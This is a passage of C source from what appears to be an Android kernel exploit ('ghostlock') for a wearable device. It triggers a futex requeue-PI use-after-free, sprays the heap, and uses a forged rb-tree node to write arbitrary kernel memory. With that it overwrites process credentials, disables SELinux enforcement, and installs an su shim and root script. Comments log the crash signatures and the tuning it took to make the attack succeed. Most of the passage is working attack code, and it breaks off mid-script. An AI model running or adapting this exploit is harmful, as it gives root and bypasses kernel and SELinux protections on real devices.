          g_wit->pt[r][c] = (uint32_t)strtoul(q, (char **)&q, 10);
        }
        break;
      }
      p = eol;
    }
  }
  /* pt_ok ONLY if we really parsed numbers: setting it unconditionally made a
   * parse failure indistinguishable from "the machine has zero free pages"
   * (measured 2026-10-04 22:37 as an all-zero row that nearly sent me hunting a
   * non-existent memory-exhaustion bug).  Require at least one full row. */
  int parsed = 0;
  for (int r = 0; r < WIT_PT_ROWS; r++)
    for (int c = 0; c < WIT_PT_COLS; c++)
      if (g_wit->pt[r][c]) parsed++;
  g_wit->pt_ok = parsed >= WIT_PT_COLS ? 1 : 0;
}

static void witness_worker_loop(void) {
  int fd = open("/proc/kpageflags", O_RDONLY);
  int open_errno = fd < 0 ? errno : 0;
  uint32_t last = 0;
  for (;;) {
    uint32_t s = g_wit->seq;
    if (s != last) {
      last = s;
      g_wit->ok = 0;
      g_wit->err = open_errno;
      if (fd >= 0) {
        unsigned long long pfn0 =
            ((unsigned long long)(g_wit->base - DIRECT_MAP_BASE) >> 12) +
            (unsigned long long)(P0_PHYS_OFFSET >> 12);
        int good = 1;
        for (int d = -4; d <= 6; d++) {
          long long p = (long long)pfn0 + d;
          unsigned long long f = 0;
          if (p < 0 ||
              pread(fd, &f, sizeof f, (off_t)(p * 8)) != (ssize_t)sizeof f) {
            good = 0;
            break;
          }
          g_wit->flags[d + 4] = f;
        }
        g_wit->ok = good;
      }
      /* Free pages per migratetype.  Only root can read this, which is why it
       * belongs here.  Parsed fresh on every request so the numbers describe
       * the state the spray just left behind. */
      witness_read_pagetypeinfo();
      __sync_synchronize();
      g_wit->ack = s;
    }
    usleep(20000);
  }
}

int run_main_route_threads(void) {
  reset_main_route_state();
  pthread_t waiter, owner, consumer;
  SYSCHK(pthread_create(&waiter, NULL, waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));
  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
    usleep(1000);
  int wtid = atomic_load(&waiter_tid);
  pr_info("main requeue target waiter_tid=%d self=%d cpu=%d\n", wtid,
          (int)syscall(SYS_gettid), sched_getcpu());
  log_sync();
  usleep(50000);
  errno = 0;
  long req = futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                      &f_pi_target, 0);
  int reqerr = errno;
  /* The upstream route only proceeds when this requeue deadlock-detects and
   * rolls back (-EDEADLK): that aborted proxy-lock rollback is what leaves the
   * rt_waiter dangling on the waiter's kernel stack, i.e. the CVE.  A requeue
   * that *succeeds* parks the waiter for real and no UAF is created, so the
   * return value has to be recorded instead of discarded. */
  pr_info("main requeue ret=%ld errno=%d (%s)\n", req, reqerr,
          reqerr == EDEADLK ? "EDEADLK as upstream expects"
                            : "NOT EDEADLK -- rollback path not taken");
  log_sync();
  /* Bump the futex word so a re-entered wait fails fast with EWOULDBLOCK, then
   * kick the waiter out of the wait it was never woken from. */
  f_wait = 1;
  if (wtid > 0) syscall(SYS_tgkill, getpid(), wtid, SIGUSR1);
  /* The store runs inside the kernel while this thread is still parked in the
   * requeued futex, and the walk can panic the box before we rejoin.  Sample
   * the node straight after the requeue so the log records whether the write
   * landed instead of relying on a post-crash read of enforce. */
  for (int i = 0; i < 60; i++) {
    int e = read_enforce();
    if (e == 0) {
      pr_success("  [ckpt] enforce=0 -- write LANDED before the join\n");
      break;
    }
    if (i == 0) pr_info("  [ckpt] post-requeue enforce=%d (waiting for the "
                        "walk)\n", e);
    if (e == -1) pr_info("  [ckpt] post-requeue enforce unreadable\n");
    if (i % 10 == 0) pr_info("  [ckpt] t+%dms enforce=%d\n", i * 10, e);
    usleep(10000);
  }
  while (!atomic_load(&route_done)) usleep(5000);
  pr_info("  [ckpt] route_done step=%d err=%d calls=%d success=%d\n",
          route_last_step, route_last_errno, atomic_load(&consumer_calls),
          atomic_load(&consumer_success));

  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 1);
  atomic_store(&owner_stop, 1);
  pthread_join(waiter, NULL);
  pthread_join(owner, NULL);
  pthread_join(consumer, NULL);

  return atomic_load(&consumer_calls) > 0 &&
         atomic_load(&consumer_success) > 0 && route_last_step == 0;
}

/* a target outside the direct map is wrong by construction, so it is worth
 * neither a spray nor a retry */
static int in_direct_map(uintptr_t target) {
  return target > DIRECT_MAP_BASE && target < g_direct_map_end;
}

/* Scope flag for GHOSTLOCK_W2_SECOND -- see the comment at its use site.
 * Set only around the W2-cred stage; every other stage keeps the clean
 * "prepare a page, write once" shape. */
static int g_w2_second_scope = 0;

static int do_one_write(uintptr_t target, const char *desc, int mode, int leaf) {
  /* defined in util.c; see the one-walk-per-owner guard there */
  extern int g_init_task_walked;
  extern int g_init_task_pending;
  pr_info("=== %s === target=0x%016zx mode=%d leaf=%d\n", desc, target, mode, leaf);
  if (!in_direct_map(target)) {
    pr_warning("  target is outside the direct map, not writing\n");
    return 0;
  }
  /* Both transports write *(target) := value through the erase left-only
   * relink: waiter words are {pc = value, right = 0, left = target} and
   * the node is RED so no color fixup runs. leaf=1 is the value=0 payload. */
  pselect_child_node = leaf ? 0 : 1;
  set_pselect_write_mode(target, mode);
  TIMER("  heap spray start");
  page_base = prepare_good_kernel_page();
  if (!page_base) { pr_warning("  heap spray failed\n"); clear_pselect_write(); return 0; }
  TIMER("  heap spray done");
  /* ================= THE GATE (phase 2 of the witness) ====================
   * Phase 1 recorded the verdict and ignored it; now a MISS REFUSES the
   * ignition and lets retry_write_stage() respray a different page.  That is the
   * whole point of round114 section 10.1: "a reclaim that missed looks exactly
   * like one that hit ... every miss is therefore fatal".  Measured MISS:
   * 2026-10-04 00:10, page=ffffff802d090000 flags=..0400 buddy=1 -> MISS(buddy).
   *
   * Scope, stated honestly so it is not over-trusted:
   *   * it can only speak once the child is ROOTED, i.e. after W2 landed.  W1
   *     and W2's first write still ignite unverified -- before that there is no
   *     privileged process able to read /proc/kpageflags (the parent is uid
   *     10089, and a pthread of the child has its own cred).
   *   * it cannot help if a run dies INSIDE the spray, which is how some of the
   *     +0x4b8 crashes were logged (195555, 000113).
   *   * a MISS costs one respray, never the run: if every attempt misses, the
   *     stage ends exactly as it does today.
   * GHOSTLOCK_WITNESS_GATE=0 restores the log-only behaviour for A/B. */
  {
    int wv = witness_check(page_base, desc);
    int gate = 1;
    {
      const char *e = getenv("GHOSTLOCK_WITNESS_GATE");
      if (e && *e && strcmp(e, "0") == 0) gate = 0;
    }
    if (wv < 0 && gate) {
      pr_warning("witness[%s]: page %016zx is NOT ours -- REFUSING to ignite on "
                 "it (retry_write_stage will respray)\n", desc, (size_t)page_base);
      clear_pselect_write();
      return 0;
    }
  }
  /* The word rb_erase stores is rb_parent_color -- zero on the leaf arm and
   * the target-ish value on the value arm -- so "which arm is loaded" is the
   * same question as "is that word zero".  A mismatch means the payload would
   * either store nothing or store the wrong value at the target. */
  int arm_matches = leaf ? (fake_right == 0) : (fake_right != 0);
  if (!arm_matches) {
    pr_warning("  payload arm mismatch leaf=%d fake_right=%016zx; skipping "
               "write\n", leaf, fake_right);
    clear_pselect_write();
    return 0;
  }
  /* ONE UNWALKED OWNER PER WALK, ENFORCED HERE.
   *
   * util.c hands owners out as g_owner_pool[g_walk_seq % g_owner_count] and
   * only ever advances g_walk_seq; a walk rewrites its owner's PI tree in
   * place, so the SECOND walk to use a given task_struct dies at
   * rt_mutex_adjust_prio_chain+0xfa8 chasing the first walk's stale waiter
   * (this is the oldest known signature of the port -- 2026-09-30, and again
   * 2026-10-03 15:44/18:00).
   *
   * The stage-boundary rebuilds are NOT sufficient, because
   * retry_write_stage() fires many walks inside a single stage.  Measured
   * 2026-10-03 19:40 (bench-2026-10-03_193555, gl178): the run made 7 walks
   * against a 6-slot pool -- W1 x1, then W2-cred x2 (cred + same-page second
   * write) for each of 3 attempts, then W3 -- the first six consumed owners
   * 0..5 and the 7th (W3's first write) wrapped onto owner[0] and panicked at
   * exactly +0xfa8.  Every earlier run died at +0x4b8 instead, so the
   * publication-race fix in consumer_thread() is what exposed this one.
   *
   * gl_build_owner_pool() spawns a fresh parked leaker thread per slot, so a
   * rebuild hands back genuinely untouched task_structs, and it resets
   * g_walk_seq.  Rebuilding only when the pool can no longer serve THIS walk
   * bounds the thread growth to one leaker set per g_owner_count walks. */
  if (g_owner_count >= 2 && g_walk_seq + 2 > g_owner_count) {
    pr_info("owner pool exhausted (walk_seq=%d of %d) -- rebuilding so this "
            "walk gets untouched owners\n", g_walk_seq, g_owner_count);
    gl_build_owner_pool();
  }
  int routed = run_main_route_threads();
  /* A walk actually RAN (fired or not, the chain was armed on this owner):
   * promote the init_task ownership marker so a later build refuses to arm
   * init_task again.  See g_init_task_pending in util.c. */
  if (g_init_task_pending) {
    g_init_task_walked = 1;
    g_init_task_pending = 0;
  }
  TIMER("  PI route done");
  /* SECOND WRITE, SAME PAGE.  Needed because this port's write lands on
   * `target` only when *(target+8) != 0, and for cred (task+0x798) that slot
   * is `cached_requested_key`, which this kernel never sets -- so the first
   * shot at 0x798 is diverted to 0x7A0.  Firing a second route at the same
   * target now sees *(0x7A0) != 0 and therefore lands on the target itself.
   * The page (and its reclaim fds) is still live inside do_one_write, and
   * every attempt re-stamps from pselect_custom_target/fake_right, so no
   * respray is required -- which is also what upstream's W2 + W2b pair does
   * via stash_prebuilt_page()/activate_prebuilt_page().
   *   GHOSTLOCK_W2_SECOND=cred | realcred | <hex> */
  {
    const char *sec = getenv("GHOSTLOCK_W2_SECOND");
    /* W2-ONLY.  The same-page second shot exists to close the cred pair
     * (upstream's W2 + W2b, via stash_prebuilt_page/activate_prebuilt_page), and
     * that is the only stage where a second store at +0x00..+0x38 of the SAME
     * page means anything.  Applied globally it also fires inside W3's and every
     * other stage's do_one_write, where the only thing it can do is write the
     * wrong word: measured 2026-10-03 18:00, W3's first write (leaf, value 0)
     * was immediately followed by an extra leaf store of 0 into
     * child_task + TASK_REAL_CRED_OFF -- i.e. the child's real_cred pointer was
     * zeroed, which is why W3's verification then failed and the retry panicked
     * at rt_mutex_adjust_prio_chain+0xfa8. */
    if (sec && *sec && routed && g_w2_second_scope) {
      uintptr_t t2 = 0;
      if (strcmp(sec, "cred") == 0 && g_child_task)
        t2 = g_child_task + TASK_CRED_OFF;
      else if (strcmp(sec, "realcred") == 0 && g_child_task)
        t2 = g_child_task + TASK_REAL_CRED_OFF;
      else
        t2 = (uintptr_t)strtoull(sec, NULL, 16);
      if (t2 && in_direct_map(t2)) {
        pr_warning("second write target=0x%016zx mode=%d (same page, no respray)\n",
                   (size_t)t2, mode);
        /* REVERTED 2026-10-01 15:4x: an earlier attempt forced shape B
         * (GHOSTLOCK_MCAST_SHAPE=b) here.  That was WRONG and harmful:
         * in shape B the node is {pc=value, rb_right=0, rb_left=target}, and
         * rb_erase() takes the "no right child" path, where the parent comes
         * from pc & ~3 -- i.e. the store becomes
         *     *(init_cred & ~3 + 8/0x10) = target
         * writing a kernel ADDRESS into the GLOBAL init_cred (the cred shared
         * by every kernel thread).  That is the most likely cause of the
         * ~15:30 freeze (bootreason=reboot, no oops: a wedged kernel, not a
         * panic) and it also means the second write never stored `value` at
         * `target` -- the child kept uid!=0 and _exit(99)'d before the root
         * script ran.
         *
         * Shape A (the default, restored here) is the proven primitive:
         * node = {pc=(target-8)&~3, rb_right=value, rb_left=0} -> the erase
         * writes `value` into the parent's child slot, i.e. *(target)=value,
         * conditional on *(target+8)==node.  The 02:57 BFU run rooted a child
         * end-to-end with exactly this. */
        /* Slot 1: the first walk consumed slot 0's lock (rb_leftmost/rb_node
         * rewritten, entry erased), so the second pass gets its own triple. */
        select_route_slot(1);
        set_pselect_write_mode(t2, mode);
        int r2 = run_main_route_threads();
        /* Restore slot 0 for the NEXT stage's first route: g_route_slot decides
         * whether prepare_skb_payload() borrows the mm lock, and every stage's
         * first route must be slot 0 again. */
        select_route_slot(0);
        pr_warning("second write routed=%d\n", r2);
      } else {
        pr_warning("second write target unresolved (%s)\n", sec);
      }
    }
  }
  /* SELF oracle.  When the target was our own cred, this process IS the
   * observation channel: no child, no helper thread, no pipe, no domain
   * switch.  If the store landed, getuid() here must read 0. */
  pr_warning("  self uid=%u euid=%u (post-route)\n",
             (unsigned)getuid(), (unsigned)geteuid());
  /* Stay alive after the route so the host can read /proc/<pid>/status and
   * /proc/<pid>/attr/current from outside.  Needed because a swapped-in cred
   * carries init_cred's SID (u:r:kernel:s0), and under enforcing that domain
   * is refused write on the inherited stdout -- the process goes silent even
   * when the write succeeded, so stdout cannot be the oracle. */
  {
    const char *ps = getenv("GHOSTLOCK_POST_ROUTE_SLEEP");
    if (ps && *ps) {
      int secs = atoi(ps);
      if (secs > 0 && secs <= 600) sleep((unsigned)secs);
    }
  }
  clear_pselect_write();
  if (!routed) {
    pr_warning("  PI route did not produce a verified write\n");
  }
  return routed;
}

/* -1 = unreadable, 0 = permissive, 1 = enforcing.  check_selinux_off() below
 * collapses that to a boolean; the holder needs the raw value. */
static int read_enforce(void) {
  int efd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
  if (efd < 0) return -1;
  char b[4] = {0};
  ssize_t n = read(efd, b, sizeof(b) - 1);
  close(efd);
  if (n <= 0) return -1;
  if (b[0] == '0') return 0;
  if (b[0] == '1') return 1;
  return -1;
}

static int check_selinux_off(void) {
  return read_enforce() == 0;
}

/* The W1 store is a single 64-bit write; nothing in this process keeps it
 * there, and anything that can call setenforce(1) through selinuxfs can put it
 * straight back.  One successful read is therefore weak evidence: sample the
 * node a few times across a couple of seconds before declaring the stage done,
 * so a racing re-enable shows up as a flap instead of a clean win. */
static void hold_selinux_off(int rounds) {
  if (rounds <= 0) return;
  int flapped = 0;
  for (int i = 0; i < rounds; i++) {
    int e = read_enforce();
    if (e < 0) {
      pr_warning("enforce unreadable on sample %d/%d\n", i + 1, rounds);
    } else if (e == 1) {
      flapped = 1;
      pr_warning("enforce read back 1 (enforcing) on sample %d/%d\n", i + 1,
                 rounds);
    } else {
      pr_info("enforce sample %d/%d: permissive\n", i + 1, rounds);
    }
    if (i + 1 < rounds) sleep(1);
  }
  if (!flapped)
    pr_info("SELinux stayed permissive across %d samples\n", rounds);
}

static int enforce_readable(void) {
  int efd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
  if (efd < 0) return 0;
  close(efd);
  return 1;
}

static int process_has_seccomp(void) {
  /* The app flow runs inside zygote, whose seccomp filter blocks
   * finit_module(2). The adb/shell flow has no filter (Seccomp: 0), and
   * fork() inherits that, so the W2 child does not need W3 there. */
  FILE *status = fopen("/proc/self/status", "r");
  if (!status) return 0;
  char line[256];
  int seccomp = 0;
  while (fgets(line, sizeof(line), status)) {
    if (strncmp(line, "Seccomp:", 8) == 0) {
      seccomp = atoi(line + 8);
      break;
    }
  }
  fclose(status);
  return seccomp != 0;
}

static void slab_drain(void) {
  /* Keep this light in untrusted_app. Aggressive fork storms trip LMK/OOM
   * (exit 137) especially right before heap spray. */
  struct timespec up;
  clock_gettime(CLOCK_BOOTTIME, &up);
  int waves = (up.tv_sec > 60) ? 2 : 1;
  int batch = (up.tv_sec > 60) ? 64 : 32;
  for (int wave = 0; wave < waves; wave++) {
    pid_t *drain = calloc((size_t)batch, sizeof(pid_t));
    if (!drain) return;
    int n = 0;
    for (int i = 0; i < batch; i++) {
      pid_t pid = fork();
      if (pid == 0) {
        pause();
        _exit(0);
      }
      if (pid > 0) drain[n++] = pid;
      else break;
    }
    for (int i = 0; i < n; i++) {
      kill(drain[i], SIGKILL);
      waitpid(drain[i], NULL, 0);
    }
    free(drain);
    sched_yield();
    usleep(20000);
  }
}

int g_core_main = 0;
int g_core_consumer = 1;

/* Busy-spin used only to bring parked wearable cores back into the active
 * mask; see ensure_active_cpus(). */
static void *wake_spin(void *arg) {
  atomic_int *stop = (atomic_int *)arg;
  while (!atomic_load(stop)) {
    volatile unsigned long x = 0;
    for (unsigned long k = 0; k < 2000; k++) x += k;
  }
  return NULL;
}

/* This wearable shrinks cpu_active_mask when idle, so at startup the allowed
 * (active) set can be a single CPU. The race needs main and consumer on
 * DISTINCT cores, so wake the others with a short load burst, then re-sample.
 * Retried a few times because the mask settles asynchronously. */
/* One unconditional 250 ms load burst. Kept SEPARATE from
 * ensure_active_cpus() because that one early-outs as soon as TWO cores are
 * active -- which is exactly the state in which one SPECIFIC core is still
 * parked. Measured 2026-10-13 (shot base3): cpu1 was parked while cpu0/2/3 were
 * active, so na>=2 made the old wake hook a no-op, the consumer fell back to
 * cpu2, and walk#1 died reading waiter->lock == 0. */
static void wake_parked_cores(void) {
  atomic_int stop;
  atomic_store(&stop, 0);
  pthread_t th[4];
  int nt = 0;
  for (int i = 0; i < 4; i++)
    if (pthread_create(&th[i], NULL, wake_spin, &stop) == 0) nt++;
  usleep(250000);
  atomic_store(&stop, 1);
  for (int i = 0; i < nt; i++) pthread_join(th[i], NULL);
}

static void ensure_active_cpus(void) {
  for (int attempt = 0; attempt < 3; attempt++) {
    cpu_set_t allowed;
    CPU_ZERO(&allowed);
    int na = 0;
    if (sched_getaffinity(0, sizeof(allowed), &allowed) == 0)
      for (int c = 0; c < CPU_SETSIZE; c++)
        if (CPU_ISSET(c, &allowed)) na++;
    if (na >= 2) return;
    wake_parked_cores();
  }
}

void init_cpu_config(void) {
  g_core_main = 0;
  g_core_consumer = 1;

  const char *s = getenv("GHOSTLOCK_CORE");
  if (s && *s) {
    long v = strtol(s, NULL, 10);
    if (v >= 0 && v < CPU_SETSIZE) {
      g_core_main = (int)v;
    } else {
      pr_warning("invalid GHOSTLOCK_CORE=%s, using %d\n", s, g_core_main);
    }
  }
  s = getenv("GHOSTLOCK_CONSUMER_CORE");
  if (s && *s) {
    long v = strtol(s, NULL, 10);
    if (v >= 0 && v < CPU_SETSIZE) {
      g_core_consumer = (int)v;
    } else {
      pr_warning("invalid GHOSTLOCK_CONSUMER_CORE=%s, using %d\n", s,
                 g_core_consumer);
    }
  } else {
    g_core_consumer = g_core_main + 1;
  }

  if (g_core_main == g_core_consumer) {
    pr_warning("main and consumer cores are the same (%d); falling back\n",
               g_core_main);
    g_core_main = 0;
    g_core_consumer = 1;
  }

  /* The wearable parks cores dynamically, so the allowed (active) set shrinks
   * when idle. Do NOT hardcode 0/1; pick two distinct active cores instead.
   * pin_to_core() additionally self-heals at pin time. */
  ensure_active_cpus(); /* wake parked cores so >=2 are active to choose from */
  /* Let pin_to_core_other()/pin_to_core_pref() heal a park that happens LATER
   * (the core mask shrinks again once the system goes idle, which is what broke
   * the second W2 route on 2026-10-02 21:5x -- see the hook's comment in
   * utils.h).  This must be the UNCONDITIONAL burst, not ensure_active_cpus():
   * the caller is asking for one specific core, and the count-based early-out
   * answers "we already have two", which is not the question. */
  g_pin_wake_hook = wake_parked_cores;
  cpu_set_t allowed;
  CPU_ZERO(&allowed);
  int avail[CPU_SETSIZE], na = 0;
  if (sched_getaffinity(0, sizeof(allowed), &allowed) == 0) {
    for (int c = 0; c < CPU_SETSIZE; c++)
      if (CPU_ISSET(c, &allowed)) avail[na++] = c;
  }
  if (na == 0) {
    pr_warning("could not read allowed cpuset; keeping %d/%d\n",
               g_core_main, g_core_consumer);
  } else {
    if (!CPU_ISSET(g_core_main, &allowed)) {
      pr_warning("core %d not active; remapping main -> %d\n",
                 g_core_main, avail[0]);
      g_core_main = avail[0];
    }
    int cons = g_core_main + 1;
    if (!CPU_ISSET(cons, &allowed) || cons == g_core_main) {
      cons = g_core_main;
      for (int i = 0; i < na; i++)
        if (avail[i] != g_core_main) { cons = avail[i]; break; }
    }
    if (cons == g_core_main && na > 1) cons = avail[1];
    g_core_consumer = cons;
    if (na < 2)
      pr_warning("only %d active CPU(s); two-core race will be degraded\n", na);
  }

  /* FORCE THE MEASURED-GOOD CONSUMER CORE (cpu 1).
   *
   * utils.h records the author's own 2026-10-13 AFU measurement: the three runs
   * whose consumer landed on cpu 1 won EVERY hop (W1, W2, W2b) and produced a
   * session Magisk; the one whose consumer landed on cpu 2 died at
   * rt_mutex_adjust_prio_chain+0x1b0 with x27 == 0.
   *
   * Reproduced 2026-10-15 on this device: consumer=1 (wq2, sh1) reached the
   * second write; consumer=2 (sk1) and consumer=3 (wq4) both died at W2 with
   * exactly +0x1b0 / x27 == 0.
   *
   * The dynamic "two distinct active cores" pick above is what moves it: this
   * wearable parks cores, so when 1 and 2 are parked the fallback silently
   * hands the consumer whichever core happens to be up (2 or 3).  That is a
   * BUG, not a preference -- wake the core and pin the measured-good one. */
  wake_parked_cores();
  if (sched_getaffinity(0, sizeof(allowed), &allowed) == 0 &&
      CPU_ISSET(1, &allowed)) {
    if (g_core_consumer != 1)
      pr_warning("consumer core %d -> 1 (dynamic pick moved it off the "
                 "measured-good core)\n", g_core_consumer);
    g_core_consumer = 1;
  } else {
    pr_warning("cpu 1 unavailable after wake; keeping consumer=%d\n",
               g_core_consumer);
  }

  pr_info("cpu pair: main=%d consumer=%d\n", g_core_main, g_core_consumer);
}

static void init_runtime_paths(void) {
  const char *home = getenv("GHOSTLOCK_HOME");
  if (!home || !home[0]) home = getenv("TMPDIR");
  if (!home || !home[0]) home = "/data/local/tmp";

  snprintf(g_home_dir, sizeof(g_home_dir), "%s", home);
  size_t n = strlen(g_home_dir);
  while (n > 1 && g_home_dir[n - 1] == '/') {
    g_home_dir[--n] = '\0';
  }
  snprintf(g_root_script_path, sizeof(g_root_script_path),
           "%s/.ghostlock_root.sh", g_home_dir);
  const char *ksu_log = getenv("GHOSTLOCK_KSU_LOG");
  if (ksu_log && ksu_log[0]) {
    snprintf(g_ksu_log_path, sizeof(g_ksu_log_path), "%s", ksu_log);
  } else {
  snprintf(g_ksu_log_path, sizeof(g_ksu_log_path),
           "%s/.ghostlock_ksu.log", g_home_dir);
  /* The payload's doors follow the home dir; see the comment above
   * g_sock_path for why /data/local/tmp cannot be assumed. */
  snprintf(g_sock_path, sizeof(g_sock_path), "%s/glroot.sock", g_home_dir);
  snprintf(g_su_path, sizeof(g_su_path), "%s/su", g_home_dir);
  snprintf(g_info_path, sizeof(g_info_path), "%s/glroot.info", g_home_dir);
  snprintf(g_pwned_path, sizeof(g_pwned_path), "%s/.gl_pwned", g_home_dir);
  snprintf(g_hook_path, sizeof(g_hook_path), "%s/glroot.hook.sh", g_home_dir);
  pr_info("runtime home=%s sock=%s su=%s\n", g_home_dir, g_sock_path,
          g_su_path);
  /* Nothing in the home directory is valid before a listener exists, and we are
   * about to start a fresh attempt -- clear whatever an earlier run left.  As
   * shell we can remove su/glroot.info and the channel files; an unlabelled
   * glroot.sock needs the payload (which purges again while permissive). */
  {
    int gone = gl_purge_artifacts(g_home_dir);
    if (gone)
      pr_info("startup: purged %d stale artifact(s) in %s\n", gone, g_home_dir);
  }
  }
  pr_info("runtime home=%s script=%s\n", g_home_dir, g_root_script_path);
}

/* Lowest start and highest end of the System RAM banks in a /proc/iomem dump.
 * A nested bank lies inside its parent, so it cannot widen either bound. */
static int iomem_map_span(FILE *f, uint64_t *map_span) {
  unsigned long long base = 0, top = 0;
  char *line = NULL;
  size_t cap = 0;
  int found = 0;

  while (getline(&line, &cap, f) > 0) {
    size_t len = strlen(line);
    unsigned long long a, b;
    int used = 0;

    while (len && (line[len - 1] == '\n' || line[len - 1] == '\r')) {
      line[--len] = '\0';
    }
    /* %n pins the match to the whole line, since sscanf returns 2 even when a
     * trailing literal mismatches */
    if (sscanf(line, " %llx-%llx : System RAM%n", &a, &b, &used) == 2 &&
        used == (int)len) {
      if (!found || a < base) {
        base = a;
        found = 1;
      }
      if (b + 1 > top) top = b + 1;
    }
  }
  free(line);

  /* the map starts at the dram base the kernel rounded down to a gib, which is
   * what memstart_addr holds */
  base &= ~((1ULL << 30) - 1);
  if (!found || top <= base) return 0;
  *map_span = top - base;
  return 1;
}

/* A rooted run leaves its /proc/iomem in the home dir, the only source for this
 * unit's direct map size. */
static void apply_iomem_cache(void) {
  char path[300], stamp[128] = "";
  uint64_t span = 0;
  int ok = 0;
  const char *release = active_offsets ? active_offsets->uname_r : "";

  snprintf(path, sizeof(path), "%s/.ghostlock_iomem", g_home_dir);
  FILE *f = fopen(path, "r");
  if (f) {
    /* the first line names the release that wrote the dump */
    if (fgets(stamp, sizeof(stamp), f)) {
      stamp[strcspn(stamp, "\r\n")] = '\0';
      ok = strncmp(stamp, "# ", 2) == 0 && strcmp(stamp + 2, release) == 0 &&
           iomem_map_span(f, &span);
    }
    fclose(f);
  }

  /* the base is rounded down to a gib, so a span under that holds no real bank,
   * and the span has to cover the dram the unit reports. it also stays inside
   * the bound the built-in geometry already uses, so a measured end can only
   * narrow what this build would otherwise trust. an unmeasurable ram rejects
   * the dump */
  long pages = sysconf(_SC_PHYS_PAGES), page_sz = sysconf(_SC_PAGE_SIZE);
  uint64_t dram = (pages > 0 && page_sz > 0)
                      ? (uint64_t)pages * (uint64_t)page_sz : 0;

  /* Tighten the direct-map upper bound to what this unit can actually address.
   *
   * The built-in bound (target.h) is IDENTITY_START + 48 GiB, and that is what
   * the mm_struct leak guard in prepare_skb_payload() compares against.  This
   * watch has 1.8 GiB of DRAM, so the guard accepted a *false* KernelSnitch
   * collision 26.7 GiB into the direct map and the walk then took a paging
   * fault on it:
   *     Unable to handle kernel paging request at virtual address
   *     ffffff8639034e80        (= the fake lock, page ffffff8639034000)
   *     Comm: gl   pc : rt_mutex_adjust_prio_chain+0x1b0
   * measured 2026-09-30, `full` run from the Wear app at BFU -- a panic where
   * the only thing wrong was the leak, which should have been a retry.
   * 2 * dram keeps every real leak with room to spare (observed leaks sit at
   * 0.9-1.6 GiB offsets) and rejects the 15x-dram outliers outright. */
  uint64_t tight_end = 0;
  if (dram) {
    tight_end = KERNELSNITCH_IDENTITY_START + 2 * dram;
    if (tight_end < g_direct_map_end) {
      pr_info("direct map: dram=%llu MB -> end=%016llx (was %016llx)\n",
              (unsigned long long)(dram >> 20),
              (unsigned long long)tight_end,
              (unsigned long long)g_direct_map_end);
      g_direct_map_end = tight_end;
    }
  }
  if (!ok || !dram || span < (1ULL << 30) || span < dram ||
      span >= DIRECT_MAP_END - DIRECT_MAP_BASE) {
    pr_info("iomem cache: no usable dump, keeping the built-in geometry\n");
    return;
  }

  {
    uint64_t measured = DIRECT_MAP_BASE + span;
    if (tight_end && tight_end < measured) measured = tight_end;
    g_direct_map_end = measured;
  }
  pr_info("iomem cache: direct_map_end=%016llx\n",
          (unsigned long long)g_direct_map_end);
}

/* The body of the published `su`, with %s standing for the command that talks
 * to the glroot.sock listener.
 *
 * HANDOFF FIRST.  If a real root manager is installed -- MagiskSU, KernelSU,
 * or anything that dropped an su on one of these paths -- exec ITS su and we
 * are out of the picture.  That is the "let the root manager take over su"
 * seam: the user keeps its policy, its manager UI, its modules, and our
 * listener is only the fallback for a device that has nothing.  Order matters:
 * the manager-specific paths come first, and /sbin/su + /system/bin/su last,
 * because a stock build either has no su there or has one that is not a root
 * su, and picking that would silently break `su` for the user.
 * (Measured 2026-09-30 with KernelSU's apk present but not installed into
 * /data/adb: none of these paths existed, so the fallback ran.) */
#define GL_SU_SHIM_BODY                                                     \
  "#!/system/bin/sh\n"                                                      \
  "# installed by ghostlock -- root via the glroot.sock listener\n"          \
  "# A real root manager wins when present (MagiskSU / KernelSU).\n"          \
  "# The listener's home IS the directory this shim lives in: the payload's\n" \
  "# --connect resolves its channel from GHOSTLOCK_HOME, and the operator's\n" \
  "# shell has no reason to have it set.  Measured 2026-10-12 09:3x, first\n"  \
  "# end-to-end success (gl236, doors open): without this the shim looked in\n" \
  "# /data/local/tmp instead of /data/local/tmp/glh, declared the channel\n"   \
  "# dead and WITHDREW the doors it had just created.\n"                     \
  /* NOTE: %-single strips the LAST component (/su) -> the shim's own dir,    \
   * which is what the comment above requires; %%-double would strip from the \
   * FIRST slash and yield "" for an absolute $0.  gl237 ships %-single. */    \
  "GHOSTLOCK_HOME=${0%/*}\n"                                                \
  "export GHOSTLOCK_HOME\n"                                                 \
  "for c in /debug_ramdisk/su /data/adb/magisk/su /data/adb/ksu/bin/su \\\n" \
  "         /sbin/su /system/bin/su; do\n"                                  \
  "  if [ -x \"$c\" ]; then exec \"$c\" \"$@\"; fi\n"                       \
  "done\n"                                                                  \
  "if [ -x /data/adb/magisk/magisk ]; then\n"                               \
  "  exec /data/adb/magisk/magisk su \"$@\"\n"                              \
  "fi\n"                                                                    \
  "exec %s --connect \"$@\"\n"

static void write_root_script(void) {
  char script[8192];
  int sfd = open(g_root_script_path, O_WRONLY | O_CREAT | O_TRUNC, 0755);
  if (sfd < 0) {
    pr_warning("open root script failed path=%s errno=%d\n",
               g_root_script_path, errno);
    return;
  }

  int n = snprintf(
      script, sizeof(script),
      "#!/system/bin/sh\n"
      "HOME_DIR='%s'\n"
      "LOG='%s'\n"
      "KSUD=\"$HOME_DIR/ksud\"\n"
      "echo \"[*] root script start uid=$(id -u) euid=$(id -u)\" >\"$LOG\"\n"
      "chmod 644 \"$LOG\" 2>/dev/null\n"
      "echo \"[*] seccomp=$(grep Seccomp /proc/self/status 2>/dev/null | tr '\\n' ' ')\" >>\"$LOG\"\n"
      "if [ ! -x \"$KSUD\" ]; then\n"
      "  KSUD=$(find /data/app -path '*/me.weishu.kernelsu.pr*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
      "fi\n"
      "if [ ! -x \"$KSUD\" ]; then\n"
      "  KSUD=$(find /data/app -path '*/me.weishu.kernelsu-*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
      "fi\n"
      "if [ ! -x \"$KSUD\" ]; then\n"
      "  KSUD=$(find /data/app -path '*/com.resukisu.resukisu*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
      "fi\n"
